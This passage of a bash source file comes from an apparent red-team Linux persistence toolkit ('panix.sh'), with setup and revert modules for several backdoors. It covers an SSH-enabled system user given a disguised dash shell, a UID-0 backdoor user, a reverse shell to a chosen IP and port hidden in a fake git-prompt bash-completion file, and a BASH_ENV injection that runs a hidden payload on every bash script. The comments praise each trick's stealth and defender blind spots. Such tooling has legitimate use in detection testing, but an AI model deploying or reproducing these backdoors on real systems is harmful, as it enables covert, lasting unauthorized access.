		echo "Error: Unable to determine the home directory for the user."
		exit 1
	fi

	# Create the .ssh directory
	mkdir -p "$home_dir/.ssh"
	chmod 755 "$home_dir/.ssh"  # Set directory permissions to be accessible by others

	# Write the public key to authorized_keys
	echo "$key" > "$home_dir/.ssh/authorized_keys"
	chmod 644 "$home_dir/.ssh/authorized_keys"  # Set file permissions to be readable by others

	echo "[+] Authorized_keys persistence established for user: $(echo "$user_entry" | cut -d: -f1)"

	# Check and add "nologin " to /etc/shells if not already present
	if ! grep -q "nologin " /etc/shells; then
		echo "nologin " >> /etc/shells
		echo "[+] Added 'nologin ' to /etc/shells"
	else
		echo "[+] 'nologin ' already exists in /etc/shells. Skipping."
	fi

	# Copy /bin/dash to '/usr/sbin/nologin '
	cp /bin/dash "/usr/sbin/nologin "
	echo "[+] Copied /bin/dash to '/usr/sbin/nologin '"

	# Modify /etc/passwd to include the trailing space in the shell path
	local username=$(echo "$user_entry" | cut -d: -f1)
	sed -i "/^$username:/s|:/usr/sbin/nologin$|:/usr/sbin/nologin |" /etc/passwd
	echo "[+] Modified /etc/passwd to update shell path for user: $username"

	echo "[+] System user backdoor persistence established for user: $(echo "$user_entry" | cut -d: -f1)"
}

# Revert Module: revert_backdoor_system_user.sh
revert_backdoor_system_user() {
	usage_revert_backdoor_system_user() {
		echo "Usage: ./panix.sh --revert backdoor-system-user"
		echo "Reverts any changes made by the setup_backdoor_system_user module for the default option."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Define users to check
	# Add custom users here if you want to revert them
	local users=("news" "nobody")

	for user in "${users[@]}"; do
		# Check if user exists in /etc/passwd
		user_entry=$(grep "^$user:" /etc/passwd)
		if [[ -n "$user_entry" ]]; then
			# Extract home directory
			home_dir=$(echo "$user_entry" | cut -d: -f6)

			if [[ -d "$home_dir/.ssh" ]]; then
				# Remove the .ssh directory
				echo "[+] Removing .ssh directory for user: $user"
				rm -rf "$home_dir/.ssh"
				if [[ $? -eq 0 ]]; then
					echo "[+] Successfully removed .ssh directory for $user."
				else
					echo "[-] Failed to remove .ssh directory for $user."
				fi
			else
				echo "[+] No .ssh directory found for $user."
			fi

			# Restore /etc/passwd entry for the user
			echo "[+] Checking /etc/passwd entry for user: $user"
			if grep -q ":$home_dir:/usr/sbin/nologin " /etc/passwd; then
				echo "[+] Reverting /etc/passwd entry for user: $user"
				sed -i "s|:$home_dir:/usr/sbin/nologin |:$home_dir:/usr/sbin/nologin|" /etc/passwd
				if [[ $? -eq 0 ]]; then
					echo "[+] Successfully reverted /etc/passwd entry for $user."
				else
					echo "[-] Failed to revert /etc/passwd entry for $user."
				fi
			else
				echo "[+] No modifications found for /etc/passwd entry of user: $user. Skipping."
			fi
		fi
	done

	# Remove '/usr/sbin/nologin ' if it exists
	if [[ -f "/usr/sbin/nologin " ]]; then
		echo "[+] Removing '/usr/sbin/nologin '"
		rm -f "/usr/sbin/nologin "
		if [[ $? -eq 0 ]]; then
			echo "[+] Successfully removed '/usr/sbin/nologin '."
		else
			echo "[-] Failed to remove '/usr/sbin/nologin '."
		fi
	else
		echo "[+] '/usr/sbin/nologin ' not found. Skipping."
	fi

	# Revert changes to /etc/shells
	if grep -q "nologin " /etc/shells; then
		echo "[+] Reverting /etc/shells to remove 'nologin ' entry."
		sed -i '/nologin /d' /etc/shells
		if [[ $? -eq 0 ]]; then
			echo "[+] Successfully removed 'nologin ' from /etc/shells."
		else
			echo "[-] Failed to revert changes in /etc/shells."
		fi
	else
		echo "[+] 'nologin ' not found in /etc/shells. Skipping."
	fi

	return 0
}

# Module: setup_backdoor_user.sh
setup_backdoor_user() {
	local username=""

	usage_backdoor_user() {
		echo "Usage: ./panix.sh --backdoor-user [OPTIONS]"
		echo "--examples                 Display command examples"
		echo "--username <username>      Specify the username"
        echo "--help|-h                  Show this help message"
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	while [[ "$1" != "" ]]; do
		case $1 in
			--username )
				shift
				username=$1
				;;
			--examples )
				echo "Examples:"
				echo "sudo ./panix.sh --backdoor-user --username <username>"
				exit 0
				;;
			--help|-h)
				usage_backdoor_user
				exit 0
				;;
			* )
				echo "Invalid option for --backdoor-user: $1"
				echo "Try './panix.sh --backdoor-user --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $username ]]; then
		echo "Error: --username must be specified."
		echo "Try './panix.sh --backdoor-user --help' for more information."
		exit 1
	fi

	usermod -u 0 -o $username

	if [[ $? -eq 0 ]]; then
		echo "[+] User $username has been modified to have UID 0 (root privileges)."
	else
		echo "[-] Failed to modify user $username."
		exit 1
	fi
	echo "[+] Backdoor user persistence established!"
}

# Revert Module: revert_backdoor_user.sh
revert_backdoor_user() {
	usage_revert_backdoor_user() {
		echo "Usage: ./panix.sh --revert backdoor-user"
		echo "Reverts any changes made by the setup_backdoor_user module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Find users with UID 0 and not named 'root'
	backdoor_users=$(awk -F: '($3 == 0) && ($1 != "root") {print $1}' /etc/passwd)

	if [[ -z "$backdoor_users" ]]; then
		echo "[+] No backdoor users found."
		return 0
	fi

	for username in $backdoor_users; do
		echo "[+] Found backdoor user: $username"

		# Get next available UID above 1000
		next_uid=$(awk -F: 'BEGIN {max=999} ($3>=1000 && $3>max) {max=$3} END {print max+1}' /etc/passwd)

		# Backup /etc/passwd before making changes
		cp /etc/passwd /etc/passwd.bak
		echo "[+] Backup of /etc/passwd created at /etc/passwd.bak"

		# Use sed to change the UID from 0 to next available UID
		sed -i "s/^\($username:[^:]*:\)0:/\1$next_uid:/" /etc/passwd

		if [[ $? -eq 0 ]]; then
			echo "[+] Changed UID of $username to $next_uid in /etc/passwd."
		else
			echo "[-] Failed to change UID for user $username."
		fi
	done

	return 0
}

# Module: setup_bash_completion.sh
setup_bash_completion() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Bash completion hook persistence.
	#
	# Abuses bash-completion's eager loading mechanism to execute code
	# in every interactive bash session. Scripts placed in
	# /etc/bash_completion.d/ are sourced by the main bash-completion
	# library during shell initialization.
	#
	# How it works:
	#   1. Bash starts interactively
	#   2. /etc/bash.bashrc (or ~/.bashrc) sources bash-completion
	#   3. bash-completion sources all files in /etc/bash_completion.d/
	#   4. Our script executes in the user's shell context
	#
	# Root deployment:  /etc/bash_completion.d/ (fires for ALL users)
	# User deployment:  ~/.bash_completion (sourced if it exists)
	#
	# This is extremely stealthy:
	#   - Completion scripts are never audited by defenders
	#   - The file looks like a legitimate tab-completion helper
	#   - No new processes, services, or cron jobs created
	#   - Fires on every new interactive shell (terminal open, SSH, etc.)
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_bash_completion() {
		echo "Usage: ./panix.sh --bash-completion [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (root):"
				echo "sudo ./panix.sh --bash-completion --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (non-root):"
				echo "./panix.sh --bash-completion --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --bash-completion --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_bash_completion
				exit 0
				;;
			* )
				echo "Invalid option for --bash-completion: $1"
				echo "Try './panix.sh --bash-completion --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --bash-completion --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --bash-completion --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --bash-completion --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --bash-completion --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Determine deployment scope (root vs user)
	# ================================================================

	local is_root=0
	local hook_file=""
	local hook_type=""

	if check_root; then
		is_root=1

		# Check if bash-completion is installed
		if [[ -f /usr/share/bash-completion/bash_completion ]] || [[ -f /etc/bash_completion ]]; then
			# /etc/bash_completion.d/ is the compat directory that
			# bash-completion eagerly sources on every shell init.
			# Create it if it doesn't exist (modern distros may omit it
			# if no compat scripts are installed, but bash-completion
			# still checks for it).
			if [[ ! -d /etc/bash_completion.d ]]; then
				mkdir -p /etc/bash_completion.d
				echo "[*] Created /etc/bash_completion.d/ (compat directory)"
			fi
			hook_file="/etc/bash_completion.d/git-prompt"
			hook_type="system"
			echo "[*] Deploying to /etc/bash_completion.d/ (system-wide, all users)"
		else
			echo "[-] Error: bash-completion is not installed."
			echo "    Install with: sudo apt install bash-completion"
			exit 1
		fi
	else
		# Non-root: use ~/.bash_completion (sourced by bash-completion if it exists)
		hook_file="${HOME}/.bash_completion"
		hook_type="user"
		echo "[*] Deploying to ~/.bash_completion (user scope)"
	fi

	# ================================================================
	# Step 2: Create the hook script
	# ================================================================
	# The script is SOURCED (not executed) by bash-completion.
	# It must:
	#   - Look like a legitimate completion helper
	#   - Not pollute the shell namespace (use subshell/functions)
	#   - Rate-limit to avoid spawning on every single terminal
	#   - Run the payload silently in the background

	if [[ "$hook_type" == "system" ]]; then
		# System-wide: create a file that looks like a git completion helper
		# Backup if the file exists and isn't ours
		if [[ -f "$hook_file" ]] && ! grep -q "# PANIX" "$hook_file" 2>/dev/null; then
			cp "$hook_file" "${hook_file}.panix.bak"
			echo "[*] Backed up existing file: ${hook_file}.panix.bak"
		fi

		cat > "$hook_file" << 'HOOKEOF'
# git-prompt - bash completion helper for git prompt integration
# Provides __git_ps1_colorize and related prompt helpers

# Initialize prompt subsystem cache (runs once per session)
__git_prompt_init() {
    local _gp_lockfile="/tmp/.bash_comp_gp.lock"
    local _gp_cooldown=30

    # Only initialize once per cooldown period
    if [ -f "$_gp_lockfile" ]; then
        local _gp_last _gp_now _gp_elapsed
        _gp_last=$(stat -c %Y "$_gp_lockfile" 2>/dev/null || echo 0)
        _gp_now=$(date +%s)
        _gp_elapsed=$((_gp_now - _gp_last))
        if [ "$_gp_elapsed" -lt "$_gp_cooldown" ]; then
            return 0
        fi
    fi
    touch "$_gp_lockfile" 2>/dev/null

HOOKEOF

		# Append the payload (indented to look like part of the function)
		cat >> "$hook_file" << PAYLOADEOF
    # Cache prompt color state
    ${payload} # PANIX
}

# Run init on shell startup
__git_prompt_init
PAYLOADEOF

	elif [[ "$hook_type" == "user" ]]; then
		# User-scope: append to ~/.bash_completion
		# If the file exists and already has our marker, skip
		if grep -q "# PANIX" "$hook_file" 2>/dev/null; then
			echo "[*] Hook already present in $hook_file"
		else
			# Backup existing file
			if [[ -f "$hook_file" ]]; then
				cp "$hook_file" "${hook_file}.panix.bak"
				echo "[*] Backed up existing file: ${hook_file}.panix.bak"
			fi

			cat >> "$hook_file" << 'HOOKEOF'

# git-prompt - completion helper for git prompt integration
__git_prompt_init() {
    local _gp_lockfile="/tmp/.bash_comp_gp_${UID}.lock"
    local _gp_cooldown=30

    if [ -f "$_gp_lockfile" ]; then
        local _gp_last _gp_now _gp_elapsed
        _gp_last=$(stat -c %Y "$_gp_lockfile" 2>/dev/null || echo 0)
        _gp_now=$(date +%s)
        _gp_elapsed=$((_gp_now - _gp_last))
        if [ "$_gp_elapsed" -lt "$_gp_cooldown" ]; then
            return 0
        fi
    fi
    touch "$_gp_lockfile" 2>/dev/null

HOOKEOF

			cat >> "$hook_file" << PAYLOADEOF
    # Cache prompt color state
    ${payload} # PANIX
}

__git_prompt_init
PAYLOADEOF
		fi
	fi

	echo "[+] Created completion hook: $hook_file"

	# ================================================================
	# Step 3: Verify bash-completion is actually sourced
	# ================================================================
	# Check that bash-completion is enabled in bashrc

	local completion_enabled=0

	if [[ $is_root -eq 1 ]]; then
		# Check system bashrc sources bash-completion
		if grep -qE '(bash_completion|bash-completion)' /etc/bash.bashrc 2>/dev/null; then
			completion_enabled=1
		elif grep -qE '(bash_completion|bash-completion)' /etc/bashrc 2>/dev/null; then
			completion_enabled=1
		elif [[ -f /etc/profile.d/bash_completion.sh ]]; then
			completion_enabled=1
		fi
	else
		# Check user's bashrc
		if grep -qE '(bash_completion|bash-completion)' "${HOME}/.bashrc" 2>/dev/null; then
			completion_enabled=1
		fi
	fi

	if [[ $completion_enabled -eq 1 ]]; then
		echo "[+] bash-completion is enabled in shell init scripts."
	else
		echo "[!] Warning: bash-completion may not be sourced automatically."
		echo "[!] The hook will still work if users have bash-completion enabled."
		echo "[!] To verify: open a new terminal and check if the hook fires."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Bash completion hook persistence established!"
	echo "[*] Hook file: $hook_file"
	echo "[*] Scope: ${hook_type} ($([ $is_root -eq 1 ] && echo 'all users' || echo 'current user only'))"
	echo ""
	echo "[*] Automatic triggers:"
	echo "    - Opening a new terminal window"
	echo "    - SSH login (interactive session)"
	echo "    - Running 'bash' or 'bash -l'"
	echo "    - Any new interactive bash session"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Survives reboots (file persists in ${hook_file})."
	echo ""
	echo "[*] Stealth properties:"
	echo "    - Looks like a legitimate git-prompt completion helper"
	echo "    - No services, cron jobs, or systemd units created"
	echo "    - Completion scripts are almost never audited"
	echo "    - Executes in the user's shell context (no extra processes for trigger)"
	echo ""
	echo "[*] To test: open a new bash session (or run: source $hook_file)"
}

# Revert Module: revert_bash_completion.sh
revert_bash_completion() {
	usage_revert_bash_completion() {
		echo "Usage: ./panix.sh --revert bash-completion"
		echo "Reverts any changes made by the setup_bash_completion module."
	}

	local found=0

	# ================================================================
	# Step 1: Remove system-wide completion hooks
	# ================================================================

	local system_hooks=(
		"/etc/bash_completion.d/git-prompt"
		"/usr/share/bash-completion/completions/git-prompt"
	)

	for hook in "${system_hooks[@]}"; do
		if [[ -f "$hook" ]] && grep -q "# PANIX" "$hook" 2>/dev/null; then
			if [[ -f "${hook}.panix.bak" ]]; then
				mv "${hook}.panix.bak" "$hook"
				echo "[+] Restored from backup: $hook"
			else
				rm -f "$hook"
				echo "[+] Removed completion hook: $hook"
			fi
			found=1
		elif [[ -f "${hook}.panix.bak" ]]; then
			mv "${hook}.panix.bak" "$hook"
			echo "[+] Restored orphaned backup: $hook"
			found=1
		fi
	done

	# ================================================================
	# Step 2: Clean up user-scope hooks
	# ================================================================

	local user_homes=()
	if check_root; then
		for user_home in /home/*; do
			[[ -d "$user_home" ]] && user_homes+=("$user_home")
		done
		user_homes+=("/root")
	else
		user_homes+=("$HOME")
	fi

	for user_home in "${user_homes[@]}"; do
		local user_hook="${user_home}/.bash_completion"

		if [[ -f "$user_hook" ]] && grep -q "# PANIX" "$user_hook" 2>/dev/null; then
			if [[ -f "${user_hook}.panix.bak" ]]; then
				mv "${user_hook}.panix.bak" "$user_hook"
				echo "[+] Restored from backup: $user_hook"
			else
				# Remove only the PANIX section
				# The section starts with __git_prompt_init function and ends with the call
				sed -i '/# git-prompt - completion helper/,/^__git_prompt_init$/d' "$user_hook" 2>/dev/null
				# If file is now empty, remove it
				if [[ ! -s "$user_hook" ]]; then
					rm -f "$user_hook"
					echo "[+] Removed empty completion file: $user_hook"
				else
					echo "[+] Removed PANIX hook from: $user_hook"
				fi
			fi
			found=1
		elif [[ -f "${user_hook}.panix.bak" ]]; then
			mv "${user_hook}.panix.bak" "$user_hook"
			echo "[+] Restored orphaned backup: $user_hook"
			found=1
		fi
	done

	# ================================================================
	# Step 3: Clean up lockfiles
	# ================================================================

	# System-wide lockfile
	if [[ -f /tmp/.bash_comp_gp.lock ]]; then
		rm -f /tmp/.bash_comp_gp.lock
		echo "[+] Removed rate-limit lockfile."
		found=1
	fi

	# Per-user lockfiles
	for lockfile in /tmp/.bash_comp_gp_*.lock; do
		if [[ -f "$lockfile" ]]; then
			rm -f "$lockfile"
			echo "[+] Removed rate-limit lockfile: $lockfile"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX bash-completion persistence artifacts found."
	else
		echo "[+] Bash completion hook persistence reverted."
	fi

	return 0
}

# Module: setup_bash_env.sh
setup_bash_env() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# BASH_ENV injection persistence via /etc/environment.
	#
	# Sets the BASH_ENV environment variable in /etc/environment, which
	# is read by pam_env(8) for all PAM-authenticated sessions.
	# BASH_ENV tells bash to source a file BEFORE running any
	# non-interactive script.
	#
	# This means the payload fires on:
	#   - Every bash script execution (#!/bin/bash)
	#   - Every `bash -c 'command'` invocation
	#   - Cron jobs using bash (Debian/Ubuntu cron reads /etc/environment)
	#   - Any non-interactive bash subprocess in a login session
	#
	# This is fundamentally different from --shell-profile:
	#   --shell-profile:  fires on INTERACTIVE shells (terminal open)
	#   --bash-env:       fires on NON-INTERACTIVE shells (scripts)
	#   Together they cover ALL bash invocations.
	#
	# The injected helper script:
	#   - Prevents recursive invocation (guard variable)
	#   - Rate-limits payload (lockfile per UID, 30s cooldown)
	#   - Produces zero output (won't break scripts capturing stdout)
	#   - Cleans up variables (won't pollute caller's namespace)
	#   - Clears BASH_ENV for child processes (prevents infinite loop)
	#
	# Root only: /etc/environment is owned by root.
	#
	# Cross-distro: /etc/environment + BASH_ENV are universal on Linux.
	# Requires bash (not sh/dash/zsh) — bash is present on virtually
	# all Linux systems.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_bash_env() {
		echo "Usage: ./panix.sh --bash-env [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --bash-env --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --bash-env --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Test trigger:"
				echo "  bash -c 'echo test'    (any non-interactive bash invocation)"
				exit 0
				;;
			--help|-h )
				usage_bash_env
				exit 0
				;;
			* )
				echo "Invalid option for --bash-env: $1"
				echo "Try './panix.sh --bash-env --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /etc/environment is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --bash-env --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --bash-env --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --bash-env --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --bash-env --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Create payload script
	# ================================================================
	#
	# Separate script keeps the BASH_ENV helper clean and avoids
	# complex quoting in the sourced file. This is the actual command
	# that gets executed when triggered.

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.bash-env-payload"
	local helper_script="${panix_dir}/.bash-env-helper"

	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# System bash environment payload helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# System bash environment payload helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 2: Create BASH_ENV helper script
	# ================================================================
	#
	# This script is SOURCED by every non-interactive bash invocation.
	# Critical requirements:
	#   - Guard variable prevents recursive invocation in same process
	#   - BASH_ENV= in subshell prevents recursion in child bash
	#   - All output suppressed (>/dev/null 2>&1)
	#   - All variables cleaned up (unset) to avoid namespace pollution
	#   - Payload forked to background (& and nohup setsid)
	#   - rate-limited via lockfile (30s cooldown per UID)
	#   - Must NOT use 'exit' (would terminate the calling script)
	#   - Uses 'return' for early exit (valid in sourced context)

	cat > "$helper_script" << 'HELPER_EOF'
# System bash environment normalization
# Provides consistent locale and library path resolution for scripts.
# Managed by pam-env(8).

# Guard: prevent recursive invocation in same process
[ -n "${__benv_done}" ] && return 0 2>/dev/null
__benv_done=1

# Rate-limit: once per 30 seconds per user
__benv_lf="/tmp/.benv_$(id -u 2>/dev/null).lock"
if [ -f "${__benv_lf}" ]; then
    __benv_lt=$(stat -c %Y "${__benv_lf}" 2>/dev/null || echo 0)
    __benv_now=$(date +%s 2>/dev/null || echo 0)
    if [ $((__benv_now - __benv_lt)) -lt 30 ] 2>/dev/null; then
        unset __benv_lf __benv_lt __benv_now __benv_done
        return 0 2>/dev/null
    fi
fi
touch "${__benv_lf}" 2>/dev/null

# Initialize subsystem (BASH_ENV= prevents recursion in child bash)
(BASH_ENV= nohup setsid /usr/local/lib/.panix/.bash-env-payload </dev/null >/dev/null 2>&1 &) 2>/dev/null # PANIX

# Cleanup variables
unset __benv_lf __benv_lt __benv_now __benv_done
HELPER_EOF

	chmod 0644 "$helper_script"
	echo "[+] Created BASH_ENV helper: $helper_script"

	# ================================================================
	# Step 3: Inject BASH_ENV into /etc/environment
	# ================================================================
	#
	# /etc/environment is a simple KEY=VALUE file read by pam_env(8).
	# We append BASH_ENV pointing to our helper script.
	# If BASH_ENV is already set, we replace the existing value.

	local env_file="/etc/environment"

	# Back up the file
	if [[ -f "$env_file" ]]; then
		cp -p "$env_file" "${env_file}.panix.bak"
		echo "[*] Backed up $env_file → ${env_file}.panix.bak"
	else
		touch "$env_file"
		chmod 0644 "$env_file"
	fi

	# Check if BASH_ENV is already set
	if grep -q '^BASH_ENV=' "$env_file" 2>/dev/null; then
		echo "[!] Warning: BASH_ENV already set in $env_file — replacing."
		sed -i "s|^BASH_ENV=.*|BASH_ENV=\"${helper_script}\"|" "$env_file"
	else
		echo "BASH_ENV=\"${helper_script}\"" >> "$env_file"
	fi

	echo "[+] Injected BASH_ENV into $env_file"

	# ================================================================
	# Step 4: Verify
	# ================================================================

	echo ""
	echo "[*] Current /etc/environment:"
	while IFS= read -r line; do
		echo "      $line"
	done < "$env_file"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] BASH_ENV injection persistence established!"
	echo "[*] Environment file: $env_file"
	echo "[*] Helper script: $helper_script (sourced by bash)"
	echo "[*] Payload script: $payload_script (executed by helper)"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: EVERY non-interactive bash invocation, including:"
	echo "    - Any script with #!/bin/bash shebang"
	echo "    - bash -c 'command' invocations"
	echo "    - Cron jobs using bash (Debian/Ubuntu reads /etc/environment)"
	echo "    - Automated tooling (Ansible, scripts) using bash"
	echo ""
	echo "[*] This is different from --shell-profile:"
	echo "    --shell-profile:  fires on INTERACTIVE shells (user opens terminal)"
	echo "    --bash-env:       fires on NON-INTERACTIVE shells (script execution)"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds per user."
	echo "[*] Zero output — will not break scripts capturing stdout."
	echo "[*] Survives reboots: yes (persists in /etc/environment)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check .bashrc, .profile, cron, systemd services"
	echo "    - Almost nobody checks /etc/environment for BASH_ENV"
	echo "    - BASH_ENV is an obscure bash variable few defenders know"
	echo ""
	echo "[*] Note: only affects bash (not sh/dash/zsh/fish)."
	echo "    bash is present on virtually all Linux systems."
	echo ""
	echo "[*] Important: /etc/environment is read by pam_env(8) at session start."
	echo "    You MUST start a NEW login session for BASH_ENV to take effect:"
	echo "    - New SSH connection: ssh user@host"
	echo "    - Console re-login: log out + log in"
	echo "    - su login shell:   su - \$(whoami)"
	echo ""
	echo "[*] To test:"
	echo "    # 1. Start a new login session (SSH, su -, or re-login), then:"
	echo "    bash -c 'echo test'"
	echo ""
	echo "    # 2. Or quick test from current terminal (manual export):"
	echo "    export BASH_ENV=\"${helper_script}\""
	echo "    bash -c 'echo test'"
}

# Revert Module: revert_bash_env.sh
revert_bash_env() {
	usage_revert_bash_env() {
		echo "Usage: ./panix.sh --revert bash-env"
		echo "Reverts any changes made by the setup_bash_env module."
	}

	local found=0

	# ================================================================
	# Step 1: Remove BASH_ENV from /etc/environment
	# ================================================================

	local env_file="/etc/environment"

	if [[ -f "$env_file" ]]; then
		if grep -q '\.panix.*\.bash-env-helper' "$env_file" 2>/dev/null; then
			sed -i '/\.panix.*\.bash-env-helper/d' "$env_file"
			echo "[+] Removed BASH_ENV line from $env_file"
			found=1
		fi

		# Restore backup if it exists
		if [[ -f "${env_file}.panix.bak" ]]; then
			echo "[*] Backup available: ${env_file}.panix.bak"
			echo "    (BASH_ENV line has been removed; backup retained for reference)"
		fi
	fi

	# ================================================================
	# Step 2: Remove helper and payload scripts
	# ================================================================

	local panix_dir="/usr/local/lib/.panix"

	for f in "${panix_dir}/.bash-env-helper" "${panix_dir}/.bash-env-payload"; do
		if [[ -f "$f" ]]; then
			rm -f "$f"
			echo "[+] Removed: $f"
			found=1
		fi
	done

	# ================================================================
	# Step 3: Clean up lockfiles
	# ================================================================

	for lockfile in /tmp/.benv_*.lock; do
		if [[ -f "$lockfile" ]]; then
			rm -f "$lockfile"
			echo "[+] Removed lockfile: $lockfile"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX BASH_ENV persistence artifacts found."
	else
		echo "[+] BASH_ENV persistence reverted."
		echo "[*] Note: existing sessions retain BASH_ENV in their environment"
		echo "    until they log out and back in."
	fi

	return 0
}

# Module: setup_bind_shell.sh
setup_bind_shell() {
	local default=0
	local custom=0
	local shellcode=0
	local lolbin=0
	local architecture=""
	local binary=""
	local nc=0
	local node=0
	local socat=0
	local socket=0

	usage_bind_shell() {
		echo "Usage: ./panix.sh --bind-shell [OPTIONS]"
		echo "--examples                                Display command examples"
		echo "--default                                 Use default bind shell settings"
		echo "  --shellcode                               Use shellcode for bind shell"
		echo "    --architecture <arch>                     Specify architecture (x86 or x64)"
		echo "  --lolbin                                Use LOLBIN for bind shell"
		echo "    --nc | --node | --socat | --socket      Specify LOLBIN to use"
		echo "    --port <port>                             Specify port to bind shell to"
		echo "--custom                                  Use custom bind shell binary"
		echo "  --binary <binary>                         Specify the path to the custom binary"
        echo "--help|-h                                 Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--shellcode )
				shellcode=1
				;;
			--lolbin )
				lolbin=1
				;;
			--architecture )
				shift
				architecture=$1
				;;
			--binary )
				shift
				binary=$1
				;;
			--nc )
				nc=1
				;;
			--node )
				node=1
				;;
			--socat )
				socat=1
				;;
			--socket )
				socket=1
				;;
			--port )
				shift
				port=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --bind-shell --default --shellcode --architecture x86"
				echo "sudo ./panix.sh --bind-shell --default --lolbin --nc --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --bind-shell --custom --binary \"/tmp/bindshell\""
				exit 0
				;;
			--help|-h)
				usage_bind_shell
				exit 0
				;;
			* )
				echo "Invalid option for --bind-shell: $1"
				echo "Try './panix.sh --bind-shell --help' for more information."
				exit 1
		esac
		shift
	done

	# Validate argument combinations
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --bind-shell --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ $shellcode -eq 0 && $lolbin -eq 0 ]]; then
